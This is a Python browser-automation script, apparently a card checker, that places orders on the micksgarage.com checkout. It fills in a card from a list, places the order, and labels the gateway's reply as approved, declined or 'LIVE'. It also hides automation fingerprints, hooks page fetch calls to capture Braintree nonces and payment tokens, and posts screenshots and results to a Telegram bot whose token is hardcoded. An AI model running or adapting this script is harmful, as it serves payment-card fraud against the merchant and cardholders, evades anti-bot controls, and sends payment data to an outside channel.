#!/usr/bin/env python3
# ============================================================
#  micks_test.py — v15 — Final
#  - Isle of Man shipping
#  - Card click (radio/label) → Braintree iframe appears
#  - Fill Card via iframe (focus-intercept)
#  - Place Order + poll charge
# ============================================================

import os
import json
import time
import asyncio
import httpx
from playwright.async_api import async_playwright

MICKS_URL = "https://www.micksgarage.com"
BASKET_URL = "https://www.micksgarage.com/basket/jfkwlhc79wazxwyuhxrp3"

SCREENSHOT_DIR = "screenshots"

TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

TEST_CARDS = ["4403930000001204|10|2028|123"]

CUSTOMER = {
    "first_name": "Wafa",
    "last_name": "Bro",
    "email": "wafabro680@gmail.com",
    "confirm_email": "wafabro680@gmail.com",
    "phone": "2013887682",
    "address1": "W45",
    "address2": "W35",
    "address3": "W45",
    "town": "Carifnia",
    "county": "W45",
    "postcode": "W45 E56",
}

BLOCK_DOMAINS = [
    "google-analytics.com", "googletagmanager.com", "doubleclick.net",
    "facebook.net", "facebook.com", "tiktok.com", "klaviyo.com",
    "clarity.ms", "bing.com", "bat.bing.com", "hotjar.com",
    "cloudflareinsights.com", "wonderpush.com", "cookie-script.com",
    "youtube.com", "ytimg.com", "googleadservices.com",
]

captured = {
    "payment_method_token": None,
    "nonce": None,
    "lookup_response": None,
    "charge_response": None,
    "redirect_url": None,
}


def log(msg):
    print(f"[MICKS] {msg}", flush=True)


async def tg_send_text(text):
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            await client.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


async def tg_send_photo(path, caption=""):
    try:
        async with httpx.AsyncClient(timeout=60) as client:
            with open(path, "rb") as f:
                await client.post(
                    f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendPhoto",
                    files={"photo": f},
                    data={"chat_id": TG_CHAT_ID, "caption": caption[:1000]},
                )
    except Exception:
        pass


async def shot(page, name, caption=""):
    try:
        os.makedirs(SCREENSHOT_DIR, exist_ok=True)
        path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
        await page.screenshot(path=path, full_page=True)
        log(f"shot → {name}")
        await tg_send_photo(path, caption or name)
        return path
    except Exception as e:
        log(f"shot err: {e}")


INIT_SCRIPT = """
Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
Object.defineProperty(navigator, 'languages', {get: () => ['en-GB', 'en']});
Object.defineProperty(navigator, 'platform', {get: () => 'Win32'});

window.__micksCaptured = {
    requests: [],
    charge_response: null,
    lookup_response: null,
    nonce: null,
    payment_method_token: null,
};

const _record = (type, method, url, body, status, response) => {
    try {
        window.__micksCaptured.requests.push({
            ts: Date.now(), type, method, url: url.substring(0, 300),
            body: body ? String(body).substring(0, 3000) : null,
            status, response: response ? String(response).substring(0, 3000) : null,
        });
        if (url.includes('/three_d_secure/lookup') && response) {
            window.__micksCaptured.lookup_response = response;
            try {
                const j = JSON.parse(response);
                if (j.paymentMethod) window.__micksCaptured.nonce = j.paymentMethod.nonce;
            } catch(e){}
        }
        if (url.includes('guestbraintreepostpayment') && response) {
            window.__micksCaptured.charge_response = response;
            try {
                const j = JSON.parse(response);
                window.__micksCaptured.payment_method_token = j.PaymentMethodToken;
            } catch(e){}
        }
    } catch(e) {}
};

const _origFetch = window.fetch;
window.fetch = function(...args) {
    const url = typeof args[0] === 'string' ? args[0] : (args[0] && args[0].url) || '';
    const method = (args[1] && args[1].method) || 'GET';
    const body = (args[1] && args[1].body) || null;
    return _origFetch.apply(this, args).then(async res => {
        let text = '';
        const ct = res.headers.get('content-type') || '';
        if (ct.includes('json') || ct.includes('text')) {
            try { const clone = res.clone(); text = await clone.text(); } catch(e){}
        }
        _record('FETCH', method, url, body, res.status, text);
        return res;
    });
};
"""


def classify_micks(status, error_code, error_msg):
    msg = (error_msg or "").lower()
    ec = error_code or 0
    if status == 1:
        return "CHARGE — approved"
    if ec == 0 and "three_d_secure" in msg:
        return "DECLINED — 3DS Failed"
    if ec == 1011 or "fraudulent" in msg:
        return "DECLINED — Fraud Rejected"
    if ec == 2044 or "call issuer" in msg:
        return "DECLINED — Call Issuer"
    if "insufficient" in msg:
        return "LIVE — Insufficient Funds"
    if status == 2:
        return f"DECLINED — {error_msg or 'Declined'}"
    return f"ERROR — {error_msg or f'Status {status}'}"


async def main():
    await tg_send_text("🚀 Micks v15 — Isle of Man + Card → Fill → Place Order")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox", "--disable-setuid-sandbox",
                "--disable-dev-shm-usage", "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
                "--window-size=1280,900",
            ],
        )
        try:
            ctx = await browser.new_context(
                user_agent=(
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                    "AppleWebKit/537.36 (KHTML, like Gecko) "
                    "Chrome/139.0.0.0 Safari/537.36"
                ),
                viewport={"width": 1280, "height": 900},
                locale="en-GB",
                timezone_id="Europe/London",
                extra_http_headers={"Accept-Language": "en-GB,en;q=0.9"},
            )
            await ctx.add_init_script(INIT_SCRIPT)

            async def block_analytics(route):
                url = route.request.url
                for d in BLOCK_DOMAINS:
                    if d in url:
                        await route.abort()
                        return
                await route.continue_()

            await ctx.route("**/*", block_analytics)
            page = await ctx.new_page()

            async def on_request(req):
                url = req.url
                try:
                    if "guestbraintreepostpayment" in url and req.method == "POST":
                        pd = req.post_data or ""
                        log(f"→ POST charge")
                        if pd:
                            try:
                                j = json.loads(pd)
                                captured["payment_method_token"] = j.get("PaymentMethodToken")
                                if j.get("BasketItems"):
                                    for bi in j["BasketItems"]:
                                        log(f"  basket: {bi.get('ProductDescription','')[:60]} £{bi.get('Price')}")
                                log(f"  Amount: {j.get('Amount')}")
                            except Exception:
                                pass
                except Exception:
                    pass

            async def on_response(resp):
                url = resp.url
                try:
                    if "api.braintreegateway.com" in url and "/three_d_secure/lookup" in url:
                        txt = await resp.text()
                        log(f"← 3DS lookup: {resp.status}")
                        try:
                            j = json.loads(txt)
                            captured["lookup_response"] = j
                            pm = j.get("paymentMethod", {})
                            captured["nonce"] = pm.get("nonce")
                            tds = pm.get("threeDSecureInfo", {})
                            log(f"  nonce: {captured['nonce']}")
                            log(f"  status: {tds.get('status')}")
                        except Exception:
                            pass

                    if "guestbraintreepostpayment" in url:
                        txt = await resp.text()
                        log(f"← charge: {resp.status}")
                        try:
                            j = json.loads(txt)
                            captured["charge_response"] = j
                            status = j.get("Status")
                            err = j.get("ErrorDetails", {})
                            ec = err.get("ErrorCode")
                            emsg = err.get("ErrorMessage")
                            log(f"  Status: {status} | ErrorCode: {ec} | Msg: {emsg}")
                            classified = classify_micks(status, ec, emsg)
                            log(f"  → {classified}")
                            await tg_send_text(
                                f"← charge\nStatus: {status}\nErrorCode: {ec}\nMessage: {emsg}\n→ {classified}"
                            )
                        except Exception:
                            pass
                except Exception:
                    pass

            page.on("request", on_request)
            page.on("response", on_response)

            # STEP 0: OPEN BASKET
            log("opening basket")
            await page.goto(BASKET_URL, wait_until="domcontentloaded", timeout=90000)
            try:
                await page.wait_for_load_state("networkidle", timeout=60000)
            except Exception:
                pass
            await page.wait_for_timeout(3000)

            try:
                for sel in ['button:has-text("ACCEPT ALL")', 'button:has-text("Accept All")', 'button:has-text("Accept")']:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        await page.wait_for_timeout(1000)
                        break
            except Exception:
                pass

            # STEP 0.5: SHIPPING → ISLE OF MAN
            log("changing shipping to Isle of Man")
            try:
                change_btn = page.locator('a:has-text("Change Shipping Country"), button:has-text("Change Shipping Country")').first
                if await change_btn.count() > 0:
                    await change_btn.click()
                    await page.wait_for_timeout(2000)

                dropdowns = page.locator('select')
                count = await dropdowns.count()
                selected = False
                for i in range(count):
                    d = dropdowns.nth(i)
                    try:
                        options = await d.locator('option').all_inner_texts()
                        if any("Isle of Man" in o for o in options):
                            await d.select_option(label="Isle of Man")
                            await page.wait_for_timeout(1500)
                            selected = True
                            break
                    except Exception:
                        continue

                if not selected:
                    await page.evaluate("""() => {
                        const sels = document.querySelectorAll('select');
                        for (const s of sels) {
                            for (const o of s.options) {
                                if (o.text.includes('Isle of Man')) {
                                    s.value = o.value;
                                    s.dispatchEvent(new Event('change', {bubbles: true}));
                                    return true;
                                }
                            }
                        }
                        return false;
                    }""")
                    await page.wait_for_timeout(2000)

                confirm = page.locator('button:has-text("Confirm"), button:has-text("Save"), button:has-text("Update")').first
                if await confirm.count() > 0:
                    await confirm.click()
                    await page.wait_for_timeout(2500)
            except Exception as e:
                log(f"shipping change err: {e}")

            await page.wait_for_timeout(2000)
            await shot(page, "00_basket_iom", "00 — Basket Isle of Man")

            # STEP 1: CHECKOUT → GUEST
            log("clicking Checkout")
            try:
                checkout_btn = page.locator('button:has-text("Checkout"), a:has-text("Checkout"), button:has-text("Secure Checkout")').first
                if await checkout_btn.count() > 0:
                    await checkout_btn.click()
            except Exception:
                pass

            await page.wait_for_timeout(3000)

            log("clicking Guest Checkout")
            guest_clicked = False
            for sel in ['button:has-text("Guest Checkout")', 'button:has-text("Guest checkout")', 'button:has-text("GUEST CHECKOUT")', 'button:has-text("Continue as Guest")']:
                try:
                    btn = page.locator(sel).first
                    if await btn.count() > 0:
                        await btn.click()
                        guest_clicked = True
                        break
                except Exception:
                    continue

            if not guest_clicked:
                try:
                    found = await page.evaluate("""() => {
                        const all = document.querySelectorAll('button, a, div[role="button"]');
                        for (const el of all) {
                            const t = (el.innerText || '').toLowerCase();
                            if (t.includes('guest') && (t.includes('checkout') || t.includes('continue'))) { el.click(); return true; }
                        }
                        return false;
                    }""")
                    if found:
                        guest_clicked = True
                except Exception:
                    pass

            if not guest_clicked:
                log("❌ Guest Checkout not found")
                return

            await page.wait_for_timeout(5000)
            await shot(page, "01_checkout", "01 — Checkout")

            # STEP 2: FILL FORM
            log("filling form")

            async def fill_by_id(elem_id, value):
                try:
                    loc = page.locator(f'#{elem_id}').first
                    if await loc.count() > 0:
                        await loc.scroll_into_view_if_needed()
                        await loc.click()
                        await page.wait_for_timeout(150)
                        await loc.fill("")
                        await page.wait_for_timeout(100)
                        await loc.type(value, delay=30)
                        await page.wait_for_timeout(150)
                        log(f"✓ filled #{elem_id}")
                        return True
                except Exception:
                    pass
                return False

            await fill_by_id('guest-first-name-input', CUSTOMER['first_name'])
            await fill_by_id('guest-last-name-input', CUSTOMER['last_name'])
            await fill_by_id('guest-email-input', CUSTOMER['email'])
            await fill_by_id('guest-confirm-email-input', CUSTOMER['confirm_email'])
            await fill_by_id('guest-phone-input', CUSTOMER['phone'])

            await fill_by_id('delivery-address-1', CUSTOMER['address1'])
            await fill_by_id('delivery-address-2', CUSTOMER['address2'])
            await fill_by_id('delivery-address-3', CUSTOMER['address3'])
            await fill_by_id('delivery-town', CUSTOMER['town'])
            await fill_by_id('delivery-county', CUSTOMER['county'])
            await fill_by_id('delivery-post-code', CUSTOMER['postcode'])

            # Country → Isle of Man
            try:
                country_select = page.locator('select[id*="country" i], select[name*="country" i], select[id*="Country" i]').first
                if await country_select.count() > 0:
                    options = await country_select.locator('option').all_inner_texts()
                    if any("Isle of Man" in o for o in options):
                        await country_select.select_option(label="Isle of Man")
                        await page.wait_for_timeout(1500)
                        log("✓ checkout country = Isle of Man")
            except Exception as e:
                log(f"checkout country err: {e}")

            await page.wait_for_timeout(1500)
            await shot(page, "02_form_filled", "02 — Form filled")

            # STEP 3: CLICK "Card" — radio/label مش PayPal
            log("clicking Card option")
            try:
                card_clicked = False

                # 1. radio input
                for sel in [
                    'input[type="radio"][value*="Card" i]',
                    'input[type="radio"][id*="card" i]',
                    'input[type="radio"][name*="payment" i][value*="Card" i]',
                ]:
                    try:
                        radio = page.locator(sel).first
                        if await radio.count() > 0:
                            await radio.scroll_into_view_if_needed()
                            await radio.check(force=True)
                            card_clicked = True
                            log(f"✓ Card radio checked via {sel}")
                            break
                    except Exception:
                        continue

                # 2. label فيه Card
                if not card_clicked:
                    labels = page.locator('label')
                    cnt = await labels.count()
                    for i in range(cnt):
                        lb = labels.nth(i)
                        try:
                            txt = (await lb.inner_text() or "").strip().lower()
                            if txt == "card" or (txt.startswith("card") and "google" not in txt and "paypal" not in txt):
                                await lb.scroll_into_view_if_needed()
                                await lb.click()
                                card_clicked = True
                                log(f"✓ Card label clicked: '{txt}'")
                                break
                        except Exception:
                            continue

                # 3. JS fallback
                if not card_clicked:
                    found = await page.evaluate("""() => {
                        const els = document.querySelectorAll('label, li, div, button, a');
                        for (const el of els) {
                            const t = (el.innerText || '').trim().toLowerCase();
                            if ((t === 'card' || t === 'pay with card' || t === 'credit card') && el.offsetParent !== null) {
                                el.click();
                                return true;
                            }
                        }
                        return false;
                    }""")
                    if found:
                        card_clicked = True
                        log("✓ Card clicked via JS")

                if not card_clicked:
                    log("❌ Card option not found")
            except Exception as e:
                log(f"card click err: {e}")

            # استنى الـ Braintree iframe يظهر
            await page.wait_for_timeout(4000)
            await shot(page, "03_card_clicked", "03 — Card clicked")

            # STEP 4: FILL CARD — Braintree hosted fields (iframe) أو inputs مباشرة
            log("filling card")

            async def fill_anywhere(selectors, value, label):
                # 1. في الصفحة الرئيسية
                for sel in selectors:
                    try:
                        el = page.locator(sel).first
                        if await el.count() > 0:
                            await el.scroll_into_view_if_needed()
                            await el.click()
                            await page.wait_for_timeout(300)
                            await page.keyboard.type(value, delay=80)
                            await page.wait_for_timeout(300)
                            log(f"✓ {label} = {value} (main, {sel})")
                            return True
                    except Exception:
                        continue
                # 2. في أي iframe
                for frame in page.frames:
                    for sel in selectors:
                        try:
                            el = frame.locator(sel).first
                            if await el.count() > 0:
                                await el.click()
                                await page.wait_for_timeout(300)
                                await el.type(value, delay=80)
                                await page.wait_for_timeout(300)
                                log(f"✓ {label} = {value} (iframe, {sel})")
                                return True
                        except Exception:
                            continue
                log(f"⚠ {label} not found")
                return False

            card_full = TEST_CARDS[0]
            parts = card_full.split("|")
            cc, mm, yy, cvv = parts[0], parts[1], parts[2][-2:], parts[3]

            await fill_anywhere([
                '[id^="bt-number-before-"]',
                'input[placeholder*="Card Number" i]',
                'input[name*="cardNumber" i]',
                'input[autocomplete*="cc-number" i]',
                'input[id*="cardNumber" i]',
            ], cc, "CardNumber")

            await fill_anywhere([
                '[id^="bt-expirationDate-before-"]',
                'input[placeholder*="Expiration" i]',
                'input[name*="expiration" i]',
                'input[autocomplete*="cc-exp" i]',
                'input[id*="expiration" i]',
            ], f"{mm}/{yy}", "Expiration")

            await fill_anywhere([
                '[id^="bt-cvv-before-"]',
                'input[placeholder*="CVV" i]',
                'input[name*="cvv" i]',
                'input[autocomplete*="cc-csc" i]',
                'input[id*="cvv" i]',
            ], cvv, "CVV")

            await page.wait_for_timeout(1500)
            await shot(page, "04_card_filled", "04 — Card filled")

            # STEP 5: TERMS
            log("checking terms")
            try:
                checkboxes = page.locator('input[type="checkbox"]')
                cb_count = await checkboxes.count()
                for i in range(cb_count):
                    cb = checkboxes.nth(i)
                    try:
                        label_txt = await cb.evaluate("""(el) => {
                            let txt = '';
                            if (el.labels && el.labels.length) txt = el.labels[0].innerText;
                            if (!txt && el.parentElement) txt = el.parentElement.innerText;
                            return (txt || '').toLowerCase();
                        }""")
                        if any(k in label_txt for k in ['terms', 'condition', 'agree', 'accept', 'policy']):
                            is_checked = await cb.is_checked()
                            if not is_checked:
                                await cb.scroll_into_view_if_needed()
                                await cb.click(force=True)
                                await page.wait_for_timeout(500)
                            log("✓ terms checked")
                            break
                    except Exception:
                        continue
            except Exception as e:
                log(f"terms err: {e}")

            # STEP 6: PLACE ORDER
            log("clicking Place Order")
            try:
                place_btn = page.locator('#cardSubmission').first
                if await place_btn.count() > 0:
                    await place_btn.scroll_into_view_if_needed()
                    await place_btn.click()
                    log("✓ Place Order clicked")
                else:
                    for sel in ['button:has-text("Place Order")', 'button:has-text("PLACE ORDER")', 'button:has-text("Pay Now")']:
                        btn = page.locator(sel).first
                        if await btn.count() > 0:
                            await btn.scroll_into_view_if_needed()
                            await btn.click()
                            log(f"✓ Place Order via {sel}")
                            break
            except Exception as e:
                log(f"place order err: {e}")

            # STEP 7: POLL
            log("polling for charge (60s)...")
            await tg_send_text("⏳ polling for charge...")
            for i in range(12):
                await page.wait_for_timeout(5000)
                try:
                    page_data = await page.evaluate("() => window.__micksCaptured || null")
                    if page_data:
                        if page_data.get("charge_response"):
                            log(f"✓ charge captured at {(i+1)*5}s")
                            cr = page_data["charge_response"]
                            captured["charge_response"] = json.loads(cr) if isinstance(cr, str) else cr
                        if page_data.get("lookup_response") and not captured["lookup_response"]:
                            lr = page_data["lookup_response"]
                            captured["lookup_response"] = json.loads(lr) if isinstance(lr, str) else lr
                        if captured["charge_response"]:
                            break
                except Exception:
                    pass

            await shot(page, "05_final", "05 — Final")

            charge = captured["charge_response"] if isinstance(captured["charge_response"], dict) else {}
            summary = {
                "payment_method_token": captured["payment_method_token"],
                "nonce": captured["nonce"],
                "charge_status": charge.get("Status"),
                "charge_error_code": charge.get("ErrorDetails", {}).get("ErrorCode") if charge else None,
                "charge_error_message": charge.get("ErrorDetails", {}).get("ErrorMessage") if charge else None,
                "transaction_id": charge.get("TransactionID") if charge else None,
                "order_id": charge.get("OrderID") if charge else None,
                "amount": charge.get("Amount") if charge else None,
                "url": page.url[:200],
            }
            log(f"FINAL: {json.dumps(summary, indent=2)}")
            await tg_send_text(f"=== FINAL ===\n{json.dumps(summary, indent=2)}")

            if charge:
                classified = classify_micks(charge.get("Status"), charge.get("ErrorDetails", {}).get("ErrorCode"), charge.get("ErrorDetails", {}).get("ErrorMessage"))
                await tg_send_text(f"🎯 RESULT: {classified}")

            await tg_send_text("✅ Done")

        except Exception as e:
            log(f"❌ exception: {e}")
            await tg_send_text(f"❌ Exception: {e}")
        finally:
            await browser.close()


if __name__ == "__main__":
    asyncio.run(main())
